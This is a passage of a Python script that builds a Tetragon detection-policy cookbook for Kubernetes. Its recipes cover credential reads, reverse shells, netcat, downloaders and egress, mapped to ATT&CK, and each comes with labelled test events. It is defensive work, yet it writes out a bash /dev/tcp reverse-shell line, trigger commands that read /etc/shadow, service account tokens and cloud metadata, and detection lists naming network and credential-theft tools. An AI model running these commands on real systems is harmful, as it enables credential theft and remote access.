"""Build the policy cookbook: cookbook/*.yaml, cookbook/index.json and the data block inside docs/cookbook.html.

  python scripts/build_cookbook.py                 # build, and stop if any recipe fails a gate
  python scripts/build_cookbook.py --check         # fail if the committed files differ from a fresh build
  python scripts/build_cookbook.py --check-attack  # compare technique names and tactics with attack.mitre.org

No model is involved. Every policy is written as the project's IR, rendered by tetrascribe.render and gated here:
- syntax, pinned CRD schema, hook catalog and blast-radius lint all pass, and the YAML parses back to the same IR;
- the read-back names every path, address, port and binary in the policy and gets its direction right;
- the hand-written events below get the hand-written verdicts. They include attacks the policy misses ("gap" events),
  so what a recipe does not catch is replayed, not only described;
- enforcement is always limited to one namespace or pod label, which is stricter than the lint.
"""
from __future__ import annotations

import argparse
import html
import json
import re
import sys
import time
import urllib.request
from pathlib import Path
from typing import Any

import yaml

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from tetrascribe.catalog import HOOKS  # noqa: E402
from tetrascribe.demo import check  # noqa: E402
from tetrascribe.ir import IR, ir_equal, validate_ir  # noqa: E402
from tetrascribe.render import render  # noqa: E402
from tetrascribe.verify import verify_text  # noqa: E402
from tetrascribe.verify.simulate import simulate  # noqa: E402

OUT = ROOT / "cookbook"
PAGE = ROOT / "docs" / "cookbook.html"
TETRAGON = "v1.8.0"
DEFAULT_NS = "prod"
# Tetragon's selectors.md lists "Max file match values (using fd or file arg): 8" on kernels 5.3 and later. v1.8.0 keeps
# Equal values in hash maps and Prefix / Postfix values in LPM tries without counting them (pkg/selectors/kernel.go,
# writeMatchStrings, writePrefixStrings), so the cap is kept here only where it is documented: file and fd arguments.
# linux_binprm (exec), string and sock arguments have no such limit.
MAX_FILE_VALUES = 8
FILE_ARG_TYPES = ("file", "fd")

# Read from attack.mitre.org on the date below; re-check with --check-attack.
ATTACK_VERSION = "20.1"
ATTACK_CHECKED = "2026-12-16"
ATTACK: dict[str, tuple[str, tuple[str, ...]]] = {
    "T1003.007": ("OS Credential Dumping: Proc Filesystem", ("Credential Access",)),
    "T1003.008": ("OS Credential Dumping: /etc/passwd and /etc/shadow", ("Credential Access",)),
    "T1021.004": ("Remote Services: SSH", ("Lateral Movement",)),
    "T1036.005": ("Masquerading: Match Legitimate Resource Name or Location", ("Stealth",)),
    "T1041": ("Exfiltration Over C2 Channel", ("Exfiltration",)),
    "T1046": ("Network Service Discovery", ("Discovery",)),
    "T1048": ("Exfiltration Over Alternative Protocol", ("Exfiltration",)),
    "T1053.003": ("Scheduled Task/Job: Cron", ("Execution", "Persistence", "Privilege Escalation")),
    "T1055.008": ("Process Injection: Ptrace System Calls", ("Stealth", "Privilege Escalation")),
    "T1055.009": ("Process Injection: Proc Memory", ("Stealth", "Privilege Escalation")),
    "T1059.004": ("Command and Scripting Interpreter: Unix Shell", ("Execution",)),
    "T1095": ("Non-Application Layer Protocol", ("Command and Control",)),
    "T1098.004": ("Account Manipulation: SSH Authorized Keys", ("Persistence", "Privilege Escalation")),
    "T1105": ("Ingress Tool Transfer", ("Command and Control",)),
    "T1136.001": ("Create Account: Local Account", ("Persistence",)),
    "T1496.001": ("Resource Hijacking: Compute Hijacking", ("Impact",)),
    "T1505.003": ("Server Software Component: Web Shell", ("Persistence",)),
    "T1528": ("Steal Application Access Token", ("Credential Access",)),
    "T1543.002": ("Create or Modify System Process: Systemd Service", ("Persistence", "Privilege Escalation")),
    "T1547.006": ("Boot or Logon Autostart Execution: Kernel Modules and Extensions", ("Persistence", "Privilege Escalation")),
    "T1548.001": ("Abuse Elevation Control Mechanism: Setuid and Setgid", ("Privilege Escalation",)),
    "T1552": ("Unsecured Credentials", ("Credential Access",)),
    "T1552.001": ("Unsecured Credentials: Credentials In Files", ("Credential Access",)),
    "T1552.004": ("Unsecured Credentials: Private Keys", ("Credential Access",)),
    "T1552.005": ("Unsecured Credentials: Cloud Instance Metadata API", ("Credential Access",)),
    "T1554": ("Compromise Host Software Binary", ("Persistence",)),
    "T1556.003": ("Modify Authentication Process: Pluggable Authentication Modules",
                  ("Defense Impairment", "Persistence", "Credential Access")),
    "T1574.006": ("Hijack Execution Flow: Dynamic Linker Hijacking", ("Stealth", "Execution")),
    "T1609": ("Container Administration Command", ("Execution",)),
    "T1610": ("Deploy Container", ("Execution",)),
    "T1611": ("Escape to Host", ("Privilege Escalation",)),
    "T1613": ("Container and Resource Discovery", ("Discovery",)),
    "T1685": ("Disable or Modify Tools", ("Defense Impairment",)),
}
TACTICS = ("Execution", "Persistence", "Privilege Escalation", "Defense Impairment", "Credential Access", "Discovery",
           "Lateral Movement", "Command and Control", "Exfiltration", "Impact")


# ---------------------------------------------------------------- building blocks

def both(*names: str) -> list[str]:
    """Each tool under /bin and /usr/bin: Tetragon sees the resolved path, which depends on the distribution."""
    return [f"{d}/{n}" for n in names for d in ("/bin", "/usr/bin")]


def arg(op: str, *values: str, index: int = 0) -> dict[str, Any]:
    return {"index": index, "operator": op, "values": list(values)}


def b_in(*v: str) -> dict[str, Any]:
    return {"operator": "In", "values": list(v)}


def b_not(*v: str) -> dict[str, Any]:
    return {"operator": "NotIn", "values": list(v)}


def read(op: str, *paths: str) -> dict[str, Any]:
    return {"hook": "security_file_permission", "match": [arg(op, *paths), arg("Equal", "4", index=1)]}


def write(op: str, *paths: str) -> dict[str, Any]:
    return {"hook": "security_file_permission", "match": [arg(op, *paths), arg("Equal", "2", index=1)]}


def execs(op: str, *paths: str) -> dict[str, Any]:
    return {"hook": "security_bprm_check", "match": [arg(op, *paths)]}


def tcp(op: str, *values: str) -> dict[str, Any]:
    return {"hook": "tcp_connect", "match": [arg(op, *values)]}


def syscall(hook: str) -> dict[str, Any]:
    return {"hook": hook, "match": []}


def ev(kind: str, process: str, target: str, outcome: str, note: str) -> dict[str, Any]:
    """One hand-labeled event. outcome: hit (must fire), ok (benign, must stay quiet), gap (an attack the policy misses)."""
    e: dict[str, Any] = {"t": kind, "process": process, "pod_labels": {"app": "web"}, "namespace": DEFAULT_NS}
    if kind == "connect":  # 10.0.0.1:443 or [::ffff:10.0.0.1]:443
        host, port = target.rsplit(":", 1)
        e.update(daddr=host.removeprefix("[").removesuffix("]"), dport=int(port))
    elif kind == "syscall":
        e["syscall"] = target
    else:
        e["path"] = target
    return {"event": e, "outcome": outcome, "note": note, "target": target}


def hit(kind: str, process: str, target: str, note: str) -> dict[str, Any]:
    return ev(kind, process, target, "hit", note)


def ok(kind: str, process: str, target: str, note: str) -> dict[str, Any]:
    return ev(kind, process, target, "ok", note)


def gap(kind: str, process: str, target: str, note: str) -> dict[str, Any]:
    return ev(kind, process, target, "gap", note)


SHELLS = ("/bin/sh", "/usr/bin/sh", "/bin/bash", "/usr/bin/bash", "/bin/dash", "/usr/bin/dash", "/bin/busybox", "/usr/bin/zsh")
READERS = (*both("cat", "head", "base64", "cp", "grep", "tar", "bash"), "/usr/bin/curl", "/bin/busybox")
DEBUGGERS = ("/usr/bin/gdb", "/usr/bin/strace", "/go/bin/dlv", "/usr/local/bin/dlv")
EXEC_WEB = "kubectl exec -n prod deploy/web -- "
TOKEN = "kubernetes.io/serviceaccount/..2026_12_15_09_30_00.123/token"
RENAME = "because a rename is not a write"
JAVA = "/opt/java/openjdk/bin/java"
# Tetragon reads the address of an AF_INET6 socket as IPv6 and looks it up only among the IPv6 values of a filter
# (bpf/process/types/sock.h and filter_addr_map in basic.h, v1.8.0). Java opens AF_INET6 sockets by default, so its
# connection to 10.0.5.20 arrives as ::ffff:10.0.5.20, which no IPv4 range matches. These are the mapped forms.
MAPPED_PRIVATE = ("::ffff:10.0.0.0/104", "::ffff:172.16.0.0/108", "::ffff:192.168.0.0/112", "::ffff:127.0.0.0/104")
TRUNCATE = "Writing with > still empties a file that exists: the truncation happens when the file is opened, before the write that is denied."

# Each recipe: policy parts (hook, match, binaries), the ATT&CK mapping, what it misses, who trips it by accident,
# a harmless trigger, hand-labeled events, and either an enforcement variant ("enforce") or the reason there is none.
RECIPES: list[dict[str, Any]] = [
    # ------------------------------------------------------------ credential access
    dict(
        id="service-account-token-read", title="Command-line tool reads the pod's service account token",
        tactic="Credential Access", techniques=["T1528", "T1552.001"],
        **read("Prefix", "/run/secrets/kubernetes.io/serviceaccount/", "/var/run/secrets/kubernetes.io/serviceaccount/"),
        binaries=b_in(*READERS),
        why="The mounted token is a ready-made login to the Kubernetes API, so it is an early target for anyone with a shell in a pod. "
            "The token file is a symlink into a dated directory, so an exact match on .../serviceaccount/token does not fire. This recipe matches the directory.",
        misses=["The application's own runtime reading the token. A compromised Python or Java process looks the same as a normal API client.",
                "The same token read on the node, under /var/lib/kubelet/pods.",
                "A copied or renamed tool. The list names binaries by path."],
        false_positives=["Entrypoint scripts that cat the token to call the API with curl.", "People debugging with kubectl exec."],
        tune="If the workload never calls the Kubernetes API, set automountServiceAccountToken: false and the file is gone.",
        trigger=EXEC_WEB + "cat /var/run/secrets/kubernetes.io/serviceaccount/token > /dev/null",
        enforce="The listed tools get EPERM. Applications that read the token with their own runtime keep working.",
        events=[
            hit("file_read", "/usr/bin/cat", "/run/secrets/" + TOKEN, "cat on the token; the kernel reports the resolved, dated path"),
            hit("file_read", "/bin/busybox", "/var/run/secrets/" + TOKEN, "the same on Alpine, where cat is busybox"),
            ok("file_read", "/usr/local/bin/app", "/run/secrets/" + TOKEN, "the application using its own identity"),
            ok("file_write", "/usr/bin/cp", "/tmp/out.txt", "the same kind of tool on another file"),
            gap("file_read", "/usr/bin/python3.12", "/run/secrets/" + TOKEN, "a script in the app's own language reads it"),
        ]),
    dict(
        id="cloud-metadata-access", title="Connection to the cloud metadata service",
        tactic="Credential Access", techniques=["T1552.005"],
        **tcp("DAddr", "169.254.169.254", "::ffff:169.254.169.254", "fd00:ec2::254"), binaries=None,
        why="On most clouds, 169.254.169.254 hands out the node's credentials to anything that can reach it. A pod that can connect may be able to act as the node. "
            "The list also has the same address as an IPv6 socket reports it, because Java and other programs that open IPv6 sockets for IPv4 "
            "addresses would otherwise slip past, and AWS's IPv6 metadata address.",
        misses=["Requests relayed through a proxy inside the cluster: the pod connects to the proxy, not to the address.",
                "Container credential endpoints such as 169.254.170.2, which are a different address.",
                "Metadata services at other addresses, such as 100.100.100.200 on Alibaba Cloud."],
        false_positives=["Cloud controllers, CNI plugins, node agents and monitoring daemons.", "Applications whose cloud SDK uses the node role on purpose."],
        tune="A NetworkPolicy that denies this address, or a required IMDSv2 with a hop limit of 1 on AWS, removes the path for ordinary pods.",
        trigger=EXEC_WEB + "curl -s -m 2 http://169.254.169.254/",
        enforce="Kills the process that connects. Keep it to application namespaces: node agents need this address.",
        events=[
            hit("connect", "/usr/bin/curl", "169.254.169.254:80", "curl asks for credentials"),
            hit("connect", "/usr/local/bin/node", "169.254.169.254:80", "server-side request forgery through the app itself"),
            hit("connect", JAVA, "[::ffff:169.254.169.254]:80", "a Java SDK: its IPv6 socket reports the address in mapped form"),
            hit("connect", "/usr/bin/curl", "[fd00:ec2::254]:80", "the IPv6 metadata address on AWS"),
            ok("connect", "/usr/local/bin/app", "169.254.20.10:53", "node-local DNS is also link-local, and is not this address"),
            gap("connect", "/usr/bin/curl", "10.0.4.12:3128", "the same request sent through an internal proxy"),
        ]),
    dict(
        id="shadow-file-read", title="Password hashes read from /etc/shadow",
        tactic="Credential Access", techniques=["T1003.008"],
        **read("Equal", "/etc/shadow", "/etc/shadow-", "/etc/gshadow", "/etc/gshadow-"),
        binaries=b_not("/usr/sbin/sshd", "/usr/lib/openssh/sshd-session", "/usr/libexec/openssh/sshd-session", *both("su", "login", "passwd"),
                       "/usr/bin/sudo", "/usr/bin/chage", "/sbin/unix_chkpwd", "/usr/sbin/unix_chkpwd"),
        why="Only login programs need the password hashes. Anything else reading them may be collecting hashes to crack offline.",
        misses=["The node's file reached through a hostPath mount. Its path inside the container is different, for example /host/etc/shadow.",
                "Programs that map the file into memory. mmap does not pass through this hook."],
        false_positives=["useradd and other account tools during image builds.", "systemd components and security scanners on nodes.",
                         "cron on nodes, which checks each job's account through PAM before it runs."],
        tune="Add your scanner's binary to the NotIn list, not its whole directory.",
        trigger=EXEC_WEB + "cat /etc/shadow > /dev/null",
        enforce="Application containers have no reason to read it. The login programs stay excluded.",
        events=[
            hit("file_read", "/usr/bin/cat", "/etc/shadow", "direct read"),
            hit("file_read", "/usr/bin/python3.12", "/etc/shadow-", "the backup copy holds hashes too"),
            ok("file_read", "/usr/sbin/unix_chkpwd", "/etc/shadow", "PAM checking a password"),
            ok("file_read", "/usr/bin/id", "/etc/passwd", "world-readable and read constantly"),
            gap("file_read", "/usr/bin/cat", "/host/etc/shadow", "the node's file through a hostPath mount"),
        ]),
    dict(
        id="process-environment-read", title="Process environment read through /proc",
        tactic="Credential Access", techniques=["T1552"],
        **read("Postfix", "/environ"), binaries=b_in(*READERS, *both("tr", "strings")),
        why="Kubernetes secrets passed as environment variables can be read back from /proc/<pid>/environ. "
            "/proc/self is a symlink to the real process number, so the recipe matches the end of the path.",
        misses=["The env and printenv commands, which print their own environment without opening a file.",
                "Programs reading the file in their own code, such as a Python script."],
        false_positives=["Support-bundle and diagnostics scripts.", "Any file that happens to be named environ."],
        tune="Mount secrets as files with tight permissions instead of passing them as environment variables.",
        trigger=EXEC_WEB + "cat /proc/1/environ > /dev/null",
        enforce="The listed tools get EPERM. ps is not on the list and keeps working.",
        events=[
            hit("file_read", "/usr/bin/cat", "/proc/1/environ", "the main process's environment"),
            hit("file_read", "/usr/bin/strings", "/proc/4121/environ", "/proc/self/environ as the kernel resolves it"),
            ok("file_read", "/usr/bin/ps", "/proc/1/environ", "ps with the e option"),
            ok("file_read", "/usr/bin/cat", "/proc/1/status", "harmless process details"),
            gap("file_read", "/usr/bin/python3.12", "/proc/1/environ", "a script reads the same file"),
        ]),
    dict(
        id="ssh-private-key-read", title="SSH private key read by something other than SSH",
        tactic="Credential Access", techniques=["T1552.004"],
        **read("Postfix", "/id_rsa", "/id_ecdsa", "/id_ed25519", "/ssh-privatekey"),
        binaries=b_not("/usr/bin/ssh", "/usr/bin/ssh-add", "/usr/bin/ssh-agent", "/usr/bin/ssh-keygen", "/usr/sbin/sshd"),
        why="Private keys open the next machine. The last name, ssh-privatekey, is the file name of the key in a mounted kubernetes.io/ssh-auth secret.",
        misses=["Keys stored under any other name, such as deploy.pem.", "Keys used through a running ssh-agent instead of read from disk."],
        false_positives=["Tools with their own SSH library, such as Argo CD, Flux and other Git clients written in Go or Java.", "Backup jobs that read home directories."],
        tune="Run it for a week, then add your Git tooling to the NotIn list.",
        trigger=EXEC_WEB + "sh -c 'echo test > /tmp/id_rsa; cat /tmp/id_rsa; rm /tmp/id_rsa'",
        no_enforce="Too many Git clients read keys with their own code. Learn the list from audit events first.",
        events=[
            hit("file_read", "/usr/bin/tar", "/root/.ssh/id_ed25519", "packing up a home directory"),
            hit("file_read", "/bin/cat", "/etc/git-secret/..2026_12_15_09_30_00.123/ssh-privatekey", "a mounted ssh-auth secret"),
            ok("file_read", "/usr/bin/ssh", "/root/.ssh/id_ed25519", "normal SSH use"),
            ok("file_read", "/usr/bin/cat", "/root/.ssh/id_ed25519.pub", "the public half"),
            gap("file_read", "/usr/bin/cat", "/keys/deploy.pem", "a key under another name"),
        ]),
    dict(
        id="node-pki-read", title="Cluster certificate keys read on a node",
        tactic="Credential Access", techniques=["T1552.004"],
        **read("Prefix", "/etc/kubernetes/pki/", "/etc/kubernetes/admin.conf", "/etc/kubernetes/super-admin.conf", "/var/lib/kubelet/pki/"),
        binaries=b_not("/usr/local/bin/kube-apiserver", "/usr/local/bin/kube-controller-manager", "/usr/local/bin/kube-scheduler", "/usr/local/bin/etcd",
                       "/usr/bin/kubelet", "/usr/local/bin/kubelet", "/usr/bin/kubeadm"),
        why="The cluster CA key can sign new administrators, and admin.conf is one already. Whoever copies them keeps control of the cluster until the CA is replaced.",
        misses=["Reads through a hostPath mount, where the path becomes something like /host/etc/kubernetes/pki.",
                "Managed control planes (EKS, GKE, AKS): their CA keys are not on machines you can watch."],
        false_positives=["Administrators using kubectl with admin.conf.", "Certificate expiry monitors and backup jobs.", "Distributions that install the components under other paths."],
        tune="The paths are kubeadm's. Check where your distribution keeps its keys and binaries.",
        trigger="sudo head -c 1 /etc/kubernetes/admin.conf > /dev/null   # on a control-plane node",
        no_enforce="It runs on control-plane nodes. A missing entry in the allowed list would stop the API server or the kubelet.",
        events=[
            hit("file_read", "/usr/bin/cp", "/etc/kubernetes/pki/ca.key", "copying the cluster CA key"),
            hit("file_read", "/usr/bin/vim", "/etc/kubernetes/admin.conf", "opening the administrator kubeconfig"),
            ok("file_read", "/usr/local/bin/kube-apiserver", "/etc/kubernetes/pki/ca.crt", "the API server loading its certificates"),
            ok("file_read", "/usr/bin/kubelet", "/var/lib/kubelet/pki/kubelet-client-2026-12-15-09-30-00.pem", "the kubelet rotating its certificate"),
            gap("file_read", "/usr/bin/cat", "/host/etc/kubernetes/pki/ca.key", "the same file through a hostPath mount"),
        ]),
    dict(
        id="process-memory-read", title="Another process's memory read through /proc",
        tactic="Credential Access", techniques=["T1003.007"],
        **read("Postfix", "/mem"), binaries=b_not(*DEBUGGERS),
        why="Secrets that never touch the disk are still in memory. Reading /proc/<pid>/mem pulls them out, and attackers have used it to take secrets from CI runners.",
        misses=["The process_vm_readv system call and ptrace, which read memory without this file.", "A debugger from the excluded list in the attacker's hands."],
        false_positives=["Crash handlers and profilers.", "Any file named mem."],
        tune="Most useful on the namespaces that run CI jobs.",
        trigger=EXEC_WEB + "head -c 1 /proc/self/mem   # an I/O error is the expected answer",
        enforce="Nothing in an application namespace should read another process's memory.",
        events=[
            hit("file_read", "/usr/bin/python3.12", "/proc/2210/mem", "a script searching a CI runner's memory for secrets"),
            hit("file_read", "/usr/bin/dd", "/proc/1/mem", "dumping the main process"),
            ok("file_read", "/usr/bin/gdb", "/proc/2210/mem", "a debugger on the excluded list"),
            ok("file_read", "/usr/bin/free", "/proc/meminfo", "memory totals, not contents"),
            gap("syscall", "/usr/bin/python3.12", "sys_process_vm_readv", "the same read by system call"),
        ]),
    # ------------------------------------------------------------ execution
    dict(
        id="web-server-spawns-shell", title="Web server starts a shell",
        tactic="Execution", techniques=["T1059.004", "T1505.003"],
        **execs("Equal", *SHELLS),
        binaries=b_in("/usr/sbin/nginx", "/usr/sbin/apache2", "/usr/sbin/httpd", "/usr/local/apache2/bin/httpd", "/usr/sbin/php-fpm", "/usr/local/sbin/php-fpm", "/usr/local/bin/php"),
        why="Web shells and command injection often end the same way: the web server process starts a shell. Few web servers do that in normal operation.",
        misses=["Commands started directly, without a shell in between.", "Other runtimes (Java, Node, Python, versioned PHP binaries such as php-fpm8.2) until you add their path.",
                "Payloads that stay inside the web server process and never start a program."],
        false_positives=["PHP applications that call exec() or shell_exec(), for example for image conversion or mail.", "Apache piped logs and CGI scripts."],
        tune="Replace the binary list with the path of your own application server.",
        trigger="curl http://YOUR-TEST-SITE/shell-test.php   # a test page that calls shell_exec('id'); kubectl exec does not count, the parent must be the web server",
        enforce="The shell does not start and the web server keeps running.",
        events=[
            hit("exec", "/usr/sbin/nginx", "/usr/bin/dash", "a shell under nginx; /bin/sh resolves to dash on Debian"),
            hit("exec", "/usr/local/sbin/php-fpm", "/bin/busybox", "PHP running system() on Alpine"),
            ok("exec", "/usr/bin/runc", "/usr/bin/bash", "a shell not started by the web server"),
            ok("exec", "/usr/sbin/nginx", "/usr/sbin/nginx", "nginx replacing itself during an upgrade"),
            gap("exec", "/usr/local/sbin/php-fpm", "/usr/bin/id", "a command started without a shell"),
            gap("exec", "/usr/bin/java", "/usr/bin/bash", "a runtime that is not on the list"),
        ]),
    dict(
        id="single-binary-allowlist", title="Anything but the one program this container exists for",
        tactic="Execution", techniques=["T1609", "T1059.004"],
        **execs("NotEqual", "/usr/sbin/nginx"), binaries=None, audit_labels={"app": "web"}, enforce_labels={"app": "web"},
        why="A container that runs one program needs no list of bad tools: every other program is news. This also shows each command run through kubectl exec.",
        misses=["Code that runs inside the allowed program, such as an exploited module or injected shellcode.", "New code loaded as a shared library, which is mapped and not executed."],
        false_positives=["Entrypoint scripts. The official nginx image starts through a shell script; set the container command to nginx itself.",
                         "Exec probes and lifecycle hooks.", "Engineers using kubectl exec."],
        tune="Change both the label and the program to match your workload. Never use this without a pod label.",
        trigger=EXEC_WEB + "ls /",
        enforce="Every other program fails to start, including exec probes and kubectl exec. Move to it only after the audit variant stays quiet across a restart.",
        events=[
            hit("exec", "/usr/bin/runc", "/usr/bin/bash", "kubectl exec into the pod"),
            hit("exec", "/usr/sbin/nginx", "/tmp/kworker", "a dropped program"),
            ok("exec", "/usr/bin/runc", "/usr/sbin/nginx", "the container starting"),
            gap("file_read", "/usr/sbin/nginx", "/etc/passwd", "an exploited nginx reading files itself, with no new program"),
        ]),
    dict(
        id="kubernetes-client-exec", title="kubectl, helm or a container client run in a pod",
        tactic="Execution", techniques=["T1609", "T1613"],
        **execs("Equal", "/usr/bin/kubectl", "/usr/local/bin/kubectl", "/usr/local/bin/helm", "/usr/bin/crictl", "/usr/local/bin/crictl", "/usr/bin/docker", "/usr/local/bin/docker", "/usr/bin/ctr"),
        binaries=None,
        why="Application images rarely ship cluster tools. When one runs, someone may be exploring what the pod's service account is allowed to do.",
        misses=["The same API calls made with curl or a client library.", "A copy downloaded under another name."],
        false_positives=["CI runners, GitOps tools and cron jobs built on a kubectl image.", "Administrators working on a node."],
        tune="Leave out the namespaces that deploy software.",
        trigger=EXEC_WEB + "kubectl version --client   # needs an image that contains kubectl",
        enforce="Sensible where nothing is supposed to manage the cluster.",
        events=[
            hit("exec", "/usr/bin/bash", "/usr/local/bin/kubectl", "kubectl from an interactive shell"),
            hit("exec", "/usr/bin/dash", "/usr/bin/docker", "a docker client next to a mounted socket"),
            ok("exec", "/usr/bin/bash", "/usr/bin/ls", "an ordinary command"),
            gap("exec", "/usr/bin/bash", "/tmp/k", "kubectl downloaded under another name"),
            gap("connect", "/usr/bin/curl", "10.96.0.1:443", "the API called with curl"),
        ]),
    dict(
        id="docker-api-access", title="Connection to a Docker daemon over TCP",
        tactic="Execution", techniques=["T1610", "T1609"],
        **tcp("DPort", "2375", "2376"), binaries=None,
        why="A Docker daemon listening on TCP without client certificates starts any container for any caller, including one that mounts the host's disk.",
        misses=["The local socket, /var/run/docker.sock. Unix sockets do not pass through tcp_connect; do not mount that socket into pods.", "A daemon on another port."],
        false_positives=["CI jobs with a docker-in-docker sidecar.", "Remote build tools."],
        tune="Leave out the CI namespace.",
        trigger=EXEC_WEB + "curl -s -m 2 http://127.0.0.1:2375/version",
        enforce="Kills the process that connects.",
        events=[
            hit("connect", "/usr/bin/curl", "10.0.3.17:2375", "looking for an open daemon on a neighbor"),
            hit("connect", "/usr/local/bin/docker", "10.0.3.17:2376", "the TLS port"),
            ok("connect", "/usr/local/bin/app", "10.0.3.17:5432", "a database"),
            gap("connect", "/usr/bin/curl", "10.0.3.17:4243", "a daemon on a non-standard port"),
        ]),
    # ------------------------------------------------------------ command and control
    dict(
        id="shell-opens-connection", title="Shell opens a network connection (reverse shell)",
        tactic="Command and Control", techniques=["T1095", "T1059.004"],
        **tcp("NotDAddr", "127.0.0.0/8", "::ffff:127.0.0.0/104", "::1"), binaries=b_in("/bin/bash", "/usr/bin/bash", "/usr/local/bin/bash", "/bin/zsh", "/usr/bin/zsh"),
        why="bash can open a TCP connection without any other program: bash -i >& /dev/tcp/ADDRESS/PORT. "
            "Then the process that connects is the shell itself, which is rare otherwise. "
            "Loopback is left out in its IPv4, mapped and IPv6 forms, because the name localhost can resolve to ::1.",
        misses=["Reverse shells written in Python, Perl, PHP or netcat: there the connecting process is not a shell. See the netcat recipe.",
                "Callbacks over UDP or DNS."],
        false_positives=["Startup scripts that wait for a database through /dev/tcp, such as wait-for-it.sh."],
        tune="If startup scripts trip it, replace them with an init container or a readiness probe.",
        trigger=EXEC_WEB + "bash -c 'exec 3<>/dev/tcp/10.96.0.1/443'   # use the address of your own kubernetes service",
        enforce="Kills the shell when it connects, so the remote side never gets a prompt.",
        events=[
            hit("connect", "/usr/bin/bash", "203.0.113.7:4444", "the classic one-line reverse shell"),
            hit("connect", "/bin/bash", "10.0.9.9:443", "a callback to another pod, on a port that looks normal"),
            ok("connect", "/usr/bin/bash", "127.0.0.1:8080", "a script checking its own pod"),
            ok("connect", "/usr/bin/bash", "[::1]:8080", "the same check through the name localhost"),
            ok("connect", "/usr/bin/curl", "203.0.113.7:443", "curl started by a shell is curl's connection"),
            gap("connect", "/usr/bin/python3.12", "203.0.113.7:4444", "the same shell written in Python"),
        ]),
    dict(
        id="netcat-exec", title="netcat or socat started",
        tactic="Command and Control", techniques=["T1095"],
        **execs("Equal", "/bin/nc.openbsd", "/bin/nc.traditional", "/usr/bin/nc.openbsd", "/usr/bin/nc.traditional", "/usr/bin/nc", "/usr/bin/ncat", "/usr/bin/socat", "/usr/bin/socat1"),
        binaries=None,
        why="netcat and socat turn a shell into a remote one and move files without HTTP. On Debian and Ubuntu nc is a symlink, so the recipe lists the files it points to.",
        misses=["busybox nc, whose path is /bin/busybox.", "A renamed or statically linked copy."],
        false_positives=["Init containers that run nc -z to wait for a port.", "Nodes whose container runtime uses socat for kubectl port-forward."],
        tune="Swap nc -z checks for readiness probes, then enforce.",
        trigger=EXEC_WEB + "nc -h",
        enforce="The program fails to start. Check your init containers first.",
        events=[
            hit("exec", "/usr/bin/bash", "/usr/bin/nc.openbsd", "nc on Debian, after the symlink is resolved"),
            hit("exec", "/usr/bin/dash", "/usr/bin/socat", "socat relaying a terminal"),
            ok("exec", "/usr/bin/bash", "/usr/bin/ncdu", "a disk usage tool with a similar name"),
            gap("exec", "/bin/busybox", "/bin/busybox", "busybox nc on Alpine"),
            gap("exec", "/usr/bin/bash", "/tmp/.x", "a renamed copy"),
        ]),
    dict(
        id="download-tool-exec", title="curl or wget run inside a pod",
        tactic="Command and Control", techniques=["T1105"],
        **execs("Equal", "/bin/curl", "/usr/bin/curl", "/usr/local/bin/curl", "/bin/wget", "/usr/bin/wget"), binaries=None,
        why="After a break-in, the next step is often to fetch more tools with whatever downloader the image has.",
        misses=["busybox wget, whose path is /bin/busybox.", "Downloads made by Python, PHP, Perl or the shell itself."],
        false_positives=["Health checks and startup scripts that use curl. Expect these on the first day."],
        tune="Use httpGet probes instead of curl in exec probes. Better still, leave download tools out of the image.",
        trigger=EXEC_WEB + "curl --version",
        enforce="Use it once audit shows no probe or startup script needs these tools. Until then it would fail health checks and restart pods.",
        events=[
            hit("exec", "/usr/bin/dash", "/usr/bin/curl", "curl piped into a shell"),
            hit("exec", "/usr/local/sbin/php-fpm", "/usr/bin/wget", "wget started by a web application"),
            ok("exec", "/usr/bin/dash", "/usr/bin/ls", "an ordinary command"),
            gap("exec", "/usr/bin/dash", "/bin/busybox", "busybox wget on Alpine"),
            gap("exec", "/usr/bin/dash", "/usr/bin/python3.12", "a one-line Python download"),
        ]),
    dict(
        id="package-manager-exec", title="Package manager run in a running container",
        tactic="Command and Control", techniques=["T1105"],
        **execs("Equal", "/usr/bin/apt", "/usr/bin/apt-get", "/usr/bin/dpkg", "/sbin/apk", "/usr/bin/rpm", "/usr/bin/dnf-3", "/usr/bin/dnf5",
                "/usr/bin/microdnf", "/usr/bin/pip3", "/usr/local/bin/pip", "/usr/local/bin/pip3"),
        binaries=None,
        why="Containers are built once and then run. Installing packages in a live one means someone is bringing tools, or the image is incomplete. Both are worth knowing.",
        misses=["python -m pip, which runs the Python binary.",
                "Versioned names such as pip3.12, which are separate files in the official Python images, and pip inside a virtual environment. Add the paths your images use.",
                "npm, gem and other language package managers.", "Tools downloaded without a package manager."],
        false_positives=["Containers that install packages on startup.", "Build jobs.", "Unattended upgrades on nodes."],
        tune="Leave out namespaces that build images.",
        trigger=EXEC_WEB + "apt-get --version",
        enforce="Works well on workloads whose images are complete.",
        events=[
            hit("exec", "/usr/bin/bash", "/usr/bin/apt-get", "installing tools by hand"),
            hit("exec", "/bin/busybox", "/sbin/apk", "the same on Alpine"),
            hit("exec", "/usr/bin/bash", "/usr/bin/dnf5", "dnf on Fedora 41 and later, where /usr/bin/dnf points to dnf5"),
            hit("exec", "/usr/bin/bash", "/usr/local/bin/pip3", "pip3 install in an official Python image"),
            ok("exec", "/usr/bin/bash", "/usr/bin/apt-cache", "a query that installs nothing"),
            gap("exec", "/usr/bin/bash", "/usr/local/bin/python3.12", "python -m pip install"),
            gap("exec", "/usr/bin/bash", "/usr/local/bin/pip3.12", "the versioned pip name"),
        ]),
    # ------------------------------------------------------------ exfiltration, impact
    dict(
        id="egress-private-only", title="Workload connects outside private networks",
        tactic="Exfiltration", techniques=["T1041", "T1048"],
        **tcp("NotDAddr", "10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8", *MAPPED_PRIVATE, "::1"),
        binaries=None, audit_labels={"app": "web"}, enforce_labels={"app": "web"},
        why="Many backends only ever talk to other services in the cluster. For those, any public address is a finding, whether it is a miner's pool, a callback or stolen data leaving. "
            "Each private range is listed twice. Java and other programs that open IPv6 sockets for IPv4 addresses report 10.0.5.20 as ::ffff:10.0.5.20, "
            "and without the second form every one of their connections would count as public.",
        misses=["Data that leaves through DNS or any other UDP traffic.", "Traffic relayed by an internal proxy, mail server or storage service."],
        false_positives=["Payment, mail, telemetry and cloud APIs.", "Clusters that give pods addresses outside these ranges, such as 100.64.0.0/10.", "Dual-stack clusters: add your IPv6 ranges.",
                         "A service mesh sidecar such as Envoy, which makes the outbound connection itself and has the pod's labels."],
        tune="Put your own pod, service and node ranges in the list, in both forms, and your workload's label in the scope.",
        trigger=EXEC_WEB + "curl -s -m 3 https://example.com -o /dev/null",
